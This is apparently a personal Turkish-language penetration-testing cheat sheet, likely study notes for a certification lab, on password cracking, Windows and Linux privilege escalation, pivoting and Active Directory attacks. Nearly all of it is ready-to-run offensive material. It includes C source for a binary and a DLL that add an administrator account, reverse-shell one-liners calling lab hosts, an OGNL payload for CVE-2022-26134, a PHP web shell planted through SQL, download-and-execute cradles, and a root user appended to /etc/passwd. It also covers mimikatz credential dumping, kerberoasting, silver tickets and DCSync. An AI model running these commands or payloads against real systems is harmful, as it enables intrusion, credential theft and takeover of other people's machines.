hashcat rule: Hashcat Wiki2, örneklerle birlikte olası tüm kural işlevlerinin bir listesini sağlar. Bir karakter eklemek istiyorsak en basit biçim, onu başına veya sonuna eklemektir. Bir karakter eklemek için $ işlevini veya bir karakterin başına gelmek için ^ işlevini kullanabiliriz. Bu işlevlerin her ikisi de işlev seçiciden sonra bir karakter bekler. Örneğin, bir dosyadaki her parolanın başına "3" eklemek istiyorsak, karşılık gelen kural işlevi ^3 olacaktır.

Sayısal değere sahip bir şifre oluştururken, birçok kullanıcı mevcut şifrenin sonuna sadece "1" rakamını ekler. Bu nedenle kelime listemizdeki tüm şifrelere "1" eklemek için $1 içeren bir kural dosyası oluşturalım. Bu kural fonksiyonuyla bir demo.rule oluşturacağız. Dosyaya doğru bir şekilde ekleyebilmek için "$" özel karakterinden kaçmamız gerekiyor.

sonuna 1 ekleme rulesi: echo \$1 > demo.rule

ruleyle görüntülemek için: hashcat -r demo.rule --stdout demo.txt

hashcat bruteforce için: hashcat -m 0 crackme.txt /usr/share/wordlists/rockyou.txt -r demo3.rule --force

hashid ve hash-identifierle hashing algoritmalarını kontrol et

powershell keepass db bulmak için: Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue

keepass dbsini johnla hashini almak için: keepass2john Database.kdbx > keepass.hash

cat keepass.hash dedikten sonra en başta yazan database kelimesini kaldırıp sadece hash kalacak şekilde ayarlayacağız.

hashcatin keepass setini bulmak için: hashcat --help | grep -i "KeePass"

hashcatla keepass dbsini kırmak için: hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule --force

ssh id-rsa sını hashe çevirmek için: ssh2john id_rsa > ssh.hash

ssh içerisindeki hashden önceki yazıyı kaldırmalıyız.

ssh crack için ruleler: c $1 $3 $7 $!
c $1 $3 $7 $@
c $1 $3 $7 $#

johna rule eklemek için: sudo sh -c 'cat /home/kali/passwordattacks/ssh.rule >> /etc/john/john.conf'

johnla ssh hash kırmak için: john --wordlist=ssh.passwords --rules=sshRules ssh.hash

chmod 600 ssh için olmazsa "stat id_rsa" olarak sorgulat.

Windows NTLM crack için user kontrol etmek: Get-LocalUser (userleri döker)

mimikatz sam modülü için: privilege::debug
token::elevate
lsadump::sam

hashcatte ntlm kırmak için: hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

cme impersonate: crackmapexec smb 172.16.1.100 -u administrator -H 3542d79d5d17bc9d3014d4d56b5e3060 --local-auth -M impersonate -o MODULE=list

smbclientle data data çekmek için: smbclient \\\\192.168.50.212\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b

psexec hash connecion için: impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@192.168.50.212

ntlmv2 crack için: hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force

ntlmv2 relay için: impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.50.212 -c "powershell -enc JABjAGwAaQBlAG4AdA..."

WINDOWS PRIVESC

sistemden toplanması gereken bilgiler: - Username and hostname
- Group memberships of the current user
- Existing users and groups
- Operating system, version and architecture
- Network information
- Installed applications
- Running processes

whoami /groups
Get-LocalUser
Get-LocalGroup
Get-LocalGroupMember adminteam
route print
netstat -ano
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname sistemde kurulu x64 x32 programları bulmak için.
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
Get-Process
password database bulmak için: Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
xamp içinde aramak için: Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
c, users içerisinde full arama için: Get-ChildItem -Path C:\Users\dave\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
runas /user:backupadmin cmd başka bir kullanıcı yerine işlem yapmak için.
mysql dosyalarını okumak için dizin: type C:\xampp\mysql\bin\my.ini

pwshell history için: Get-History
history için path: (Get-PSReadlineOption).HistorySavePath

pwshell Pssession için: $password = ConvertTo-SecureString "qwertqwertqwert123!!" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("daveadmin", $password)
Enter-PSSession -ComputerName CLIENTWK220 -Credential $cred

winrm için: evil-winrm -i 192.168.50.220 -u daveadmin -p "qwertqwertqwert123\!\!"

iwrle http serverden dosya çekmek için: iwr -uri http://192.168.118.2/winPEASx64.exe -Outfile winPEAS.exe

çalışan servisleri incelemek için: Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

servis üzerindeki izinleri kontrol etmek için: icacls "C:\xampp\apache\bin\httpd.exe"
icacls "C:\xampp\mysql\bin\mysqld.exe"

zararlı binary c kodu: #include <stdlib.h>

int main ()
{
  int i;
  
  i = system ("net user dave2 password123! /add");
  i = system ("net localgroup administrators dave2 /add");
  
  return 0;
}

sonrasında derlemek için: x86_64-w64-mingw32-gcc adduser.c -o adduser.exe

servis başlangıç şeklini öğrenmek için: Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}

shutdown için: shutdown /r /t 0

iwrle data çekmek: iwr -uri http://192.168.119.3/PowerUp.ps1 -Outfile PowerUp.ps1

powerup modifiable service modülü için: powershell -ep bypass
. .\PowerUp.ps1
Get-ModifiableServiceFile

powerup hatayı çözmek için: $ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe' | Get-ModifiablePath -Literal
$ModifiableFiles
$ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe argument' | Get-ModifiablePath -Literal
$ModifiableFiles
$ModifiableFiles = echo 'C:\xampp\mysql\bin\mysqld.exe argument -conf=C:\test\path' | Get-ModifiablePath -Literal
$ModifiableFiles

pwshell service enum: Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

exelerin daha detaylı incelemesi için: procmon.exe

servis restart için: Restart-Service BetaService

path kontrolü için: $env:path

modify edilmiş zararlı dll: #include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        int i;
  	    i = system ("net user dave2 password123! /add");
  	    i = system ("net localgroup administrators dave2 /add");
        break;
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        break;
        case DLL_THREAD_DETACH: // A thread exits normally.
        break;
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        break;
    }
    return TRUE;
}

çalışan hizmetleri incelemek için: Get-CimInstance -ClassName win32_service | Select Name,State,PathName

unquoted service path bulmak için: wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """

icalcs: icacls "C:\Program Files"

powerup unqouted service path : Get-UnquotedService

scheduled task kontrol için: schtasks /query /fo LIST /v

printspoofer için: .\PrintSpoofer64.exe -i -c powershell.exe

LINUX PRIVESC

hostname için: hostname

linux bilgi toplamak için: cat /etc/issue
cat /etc/os-release
uname -a

servisleri listelemek için: ps aux

yönlendirmeleri görmek için: routel

netstat -ano veya ss -anp kullanarak aktif bağlantıları kontrol edebiliriz.

firewall kurallarını kontrol etmek için: cat /etc/iptables/rules.v4

crontabları kontrol etmek için: ls -lah /etc/cron*

geçerli crontabları görmek için: crontab -l
sudo crontab -l

debian tabanlıda kurulu uygulamaları görmek için: dpkg -l

linux writable dizinleri bulmak için: find / -writable -type d 2>/dev/null

mount edilecek tüm sürücüleri görmek için: cat /etc/fstab

mount edilmiş tum diskleri görmek için: mount

diskleri kontrol etmek için: lsblk

lsmod

device bilgilerini incelemek için: /sbin/modinfo libata

suid bulmak için: find / -perm -u=s -type f 2>/dev/null

linux otomatize privesc check için: ./unix-privesc-check standard > output.txt

environment variable kontrol etmek için: env

wordlist oluşturmak için: crunch 6 6 -t Lab%%% > wordlist

sudo komutuyla yükseltmek için: sudo -l sonras sudo -i 

servislerde şifre aramak için: watch -n 1 "ps -aux | grep pass"

tcpdumpla trafikte geçen şifreyi aramak için: sudo tcpdump -i lo -A | grep "pass"

cronjonları incelemek için: grep "CRON" /var/log/syslog

cronjoba revshell almak için: echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.1.1 1234 >/tmp/f" >> user_backups.sh

passwdye yazıp root olmak için: openssl passwd w00t

echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd  (w00t şifresini hash algoritması haline getirdik)

passwd processini incelemek için: ps u -C passwd

process uid incelemek için: grep Uid /proc/1932/status

passwd uid incelemek için: ls -asl /usr/bin/passwd

suid privesc için: find /home/joe/Desktop -exec "/usr/bin/bash" -p \;

suid manuel bakmak için: /usr/sbin/getcap -r / 2>/dev/null

gtfobins perl için suid: perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

sudoyla izin verilen komutları incelemek için: sudo -l

tcpdump komutu sudo abuse için gtfobinse bak

apparmoru kontrol etmek için: aa-status

apt-get sudo abuse payloadı: sudo apt-get changelog apt   !/bin/sh

kernel versiyon için: uname -r ve mimari için: arch

searchsploit exploit aramak için: searchsploit "linux kernel Ubuntu 16 Local Privilege Escalation"   | grep  "4." | grep -v " < 4.4.0" | grep -v "4.8"

scp ile copy: scp cve-2017-16995.c joe@192.168.123.216:

c compile etmek için: gcc cve-2017-16995.c -o cve-2017-16995

PORT FORWARDING

rapid7 den de exploit bak

decoded command execution payload: /${new javax.script.ScriptEngineManager().getEngineByName("nashorn").eval("new java.lang.ProcessBuilder().command('bash','-c','bash -i >& /dev/tcp/10.0.0.28/1270 0>&1').start()")}/   CVE-2022-26134

socat port forwarding komutu: socat -ddd TCP-LISTEN:2345,fork TCP:10.4.50.215:5432

port forwarding yapılmış confluence makinesine sql atmak için: psql -h 192.168.50.63 -p 2345 -U postgres

postgresql komutları: database listelemek için: \l
 \c confluence database seçmek için.
select * from cwd_user; cwd user tablosunu çekmek için.

ssh username elde ettikten sonra ssh connection için port forwarding: socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22
ortadaki makineye yönlendirilmiş olan ssh portunu ssh üzerinden kullanmak için: ssh database_admin@192.168.50.63 -p2222

ip route komutuyla networku erişimlerini kontrol et

netcatla subneti taramak için script: for i in $(seq 1 254); do nc -zv -w 1 172.16.50.$i 445; done

ssh tunelle port forwarding: ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215

smbclient port belirterek smb share bakmak için: smbclient -p 4455 -L //192.168.50.63/ -U hr_admin --password=Welcome1234

dinamik port forwarding: ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215
sonra kali makinesinden bak: tail /etc/proxychains4.conf

proxychainsle nmap: proxychains nmap -vvv -sT --top-ports=20 -Pn 172.16.50.217

ssh server başlatmak için: sudo systemctl start ssh

ssh server kontrol etmek için: sudo ss -ntplu

PasswordAuthentication to yes in /etc/ssh/sshd_config. 

tty shel için: python3 -c 'import pty; pty.spawn("/bin/bash")'

(remote)back ssh için: ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@192.168.118.4

remote dynamic için: ssh -N -R 9998 kali@192.168.118.4

tail /etc/proxychains4.conf
socks5 127.0.0.1 9998
proxychains nmap -vvv -sT --top-ports=20 -Pn -n 10.4.50.64

socat: socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22 (port 2222 yi karşı 22 ye yönlendir)
sshuttle ile ortaki makineden sonraki makineye gitmek için: sshuttle -r database_admin@192.168.50.63:2222 10.4.50.0/24 172.16.50.0/24

windows port forwarding için: ssh.exe
varsayılan olarak %systemdrive%\Windows\System32\OpenSSH konumunda scp.exe, sftp.exe, ssh.exe ve diğer ssh-* yardımcı programlarını bulacaktır.

windowstan remote dynamic port forwarding için: ssh -N -R 9998 kali@192.168.118.4

SELECT load_file("C:\xampp\apache\conf\httpd.conf") from information_schema

apache başlatmak için: sudo systemctl start apache2

SELECT "<? echo passthru($_GET['cmd']); ?>" INTO OUTFILE 'c:/xampp/htdocs/shell.php'

find netcat: find / -name nc.exe 2>/dev/null

apache sunucusunun altına atmak için: sudo cp /usr/share/windows-resources/binaries/nc.exe /var/www/html/

def cmd = "powershell -nop -c IEX(New-Object Net.WebClient).DownloadString('http://your_ip/shell.ps1')"; ["cmd.exe", "/c", cmd].execute()

powershell localden dosya çekmek için: powershell wget -Uri http://192.168.118.4/nc.exe -OutFile C:\Windows\Temp\nc.exe

ana makinede listeneri açtıktan sonra netcati karşıdan başlatmak için: C:\Windows\Temp\nc.exe -e cmd.exe 192.168.118.4 4446

reg query HKCU\Software\

Get-Content C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt

chisel server -p 8000 --reverse

chisel client 192.168.x.x:8000 R:3306:127.0.0.1:3306

reg save hklm\sam c:\path\sam

reg save hklm\system c:\path\system

mimikatz.exe "privilege::debug" "lsadump::sam /system:system /sam:sam

msfvenom -p window s/x 64/shell_reverse_tcp

certutil.exe -urlcache -f http://192.168.11.11/nmd.exe nmd.exe

wget http://192.168.11.11/nmd.exe -outfile nmd.exe

IEX((New-Object System.Net.WebClient).Downloadstring('http://192.168.11.11/nmd.ps1'))

nmd -program "C:\Users\tlg\nmd.exe

plink.exe yi bulmak için: find / -name plink.exe 2>/dev/null

plinkle rdpyi açmak için: C:\Windows\Temp\plink.exe -ssh -l kali -pw <YOUR PASSWORD HERE> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.118.4

plinkle cmdyi çağırmak için: cmd.exe /c echo y | .\plink.exe -ssh -l kali -pw <YOUR PASSWORD HERE> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.41.7.

local makinede açılan portla rdp yapmak için: xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:127.0.0.1:9833

privilege::debug
sekurlsa::logonpasswords
token::elevate
lsadump::sam /inject
lsadump::secrets


netshle port forward için: netsh interface portproxy add v4tov4 listenport=2222 listenaddress=192.168.50.64 connectport=22 connectaddress=10.4.50.215

netstatla spesifik port bakmak için: netstat -anp TCP | find "2222"

netsh interface kontrolü için: netsh interface portproxy show all

netsh için firewall kuralı eklemek için: netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=192.168.50.64 localport=2222 action=allow

./chisel server -p 8888 --reverse -v
chisel.exe client 192.168.11.11:3131 R:3232:socks 
/etc/proxychains4.conf

firewall delete rule: netsh advfirewall firewall delete rule name="port_forward_ssh_2222"

Active directory PDC bulmak için: [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()

powerview kullanımı için: Import-Module .\PowerView.ps1
Get-NetDomain
Get-NetUser
Get-NetUser | select cn
Get-NetUser | select cn,pwdlastset,lastlogon
Get-NetGroup | select cn
Get-NetGroup "Sales Department" | select member
SPN çağırmak için: Get-NetUser -SPN | select samaccountname,serviceprincipalname

nslookupla ip çözmek için: nslookup.exe web04.corp.com



AD ACL ACE izin yapılandırma örneği: GenericAll: Full permissions on object
GenericWrite: Edit certain attributes on the object
WriteOwner: Change ownership of the object
WriteDACL: Edit ACE's applied to object
AllExtendedRights: Change password, reset password, etc.
ForceChangePassword: Password change for object
Self (Self-Membership): Add ourselves to for example a group

powervievle acl kontrolü için: Get-ObjectAcl -Identity stephanie

SID i isme çevirmek için: Convert-SidToName S-1-5-21-1987370270-658905905-1781884369-1104

toplu sid dönüştürmek için: "S-1-5-21-1987370270-658905905-1781884369-512","S-1-5-21-1987370270-658905905-1781884369-1104","S-1-5-32-548","S-1-5-18","S-1-5-21-1987370270-658905905-1781884369-519" | Convert-SidToName

powerview dosya paylaşımlarını bulmak için: Find-DomainShare
ls \\dc1.corp.com\sysvol\corp.com\
ls \\dc1.corp.com\sysvol\corp.com\Policies\
cat \\dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml

OTOMATİZE AD ENUM

PingCastle

Sharphound için: Import-Module .\Sharphound.ps1
Get-Help Invoke-BloodHound
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Users\stephanie\Desktop\ -OutputPrefix "corp audit"

Bloodhound tarafi için: sudo neo4j start
bloodhound

Powershell password bruteforce spray için: .\Spray-Passwords.ps1 -Pass Nexus123! -Admin

kerbrute yle password bruteforce spray için: .\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "Nexus123!"

kerbero as-rep roasting için: impacket-GetNPUsers -dc-ip 192.168.50.70  -request -outputfile hashes.asreproast corp.com/pete
hashcat --help | grep -i "Kerberos"
sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

windowsta rubeusla asrep roasting için: .\Rubeus.exe asreproast /nowrap

rubeusla kerberoasting yapmak için: .\Rubeus.exe kerberoast /outfile:hashes.kerberoast
cat hashes.kerberoast
hashcat --help | grep -i "Kerberos"
sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

kerberoasting = tgs bruteforce // asrep roasting= asrep bruteforce

linuxtan kerberosting: sudo impacket-GetUserSPNs -request -dc-ip 192.168.50.70 corp.com/pete
sudo hashcat -m 13100 hashes.kerberoast2 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

iwr yle sunucuya default passle erişim denemesi: iwr -UseDefaultCredentials http://web04

mimikatzle hash çekmek için: privilege::debug
sekurlsa::logonpasswords

silver ticket için ntml hash aldıktan sonra sid almak için: whoami /user
mimikatzla silver ticket oluşturmak için: kerberos::golden /sid:S-1-5-21-1987370270-658905905-1781884369 /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin

ticketi doğrulamak için: klist

iwr yle tekrar aynı sunucuya erişimi sorgulamak için ( mimikatzla silver ticketi alıp kaydettikten sonra) : iwr -UseDefaultCredentials http://web04

dcsync için: .\mimikatz.exe
lsadump::dcsync /user:corp\dave

ntlm hash kırmak için: hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force
Dcsnycle administrator ntlm hash almak için: lsadump::dcsync /user:corp\Administrator

Linux üzerinden dcsync için: impacket-secretsdump -just-dc-user dave corp.com/jeffadmin:"BrouhahaTungPerorateBroom2023\!"@192.168.50.70

wmicle uzaktan calculator çağırmak için: wmic /node:192.168.50.73 /user:jen /password:Nexus123! process call create "calc"

powershell de pscredential oluşturmak için: $username = 'jen';
$password = 'Nexus123!';
$secureString = ConvertTo-SecureString $password -AsPlaintext -Force;
$credential = New-Object System.Management.Automation.PSCredential $username, $secureString;

cim session oluşturmak için: $options = New-CimSessionOption -Protocol DCOM
$session = New-Cimsession -ComputerName 192.168.50.73 -Credential $credential -SessionOption $Options 
$command = 'calc';

Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine =$Command};


















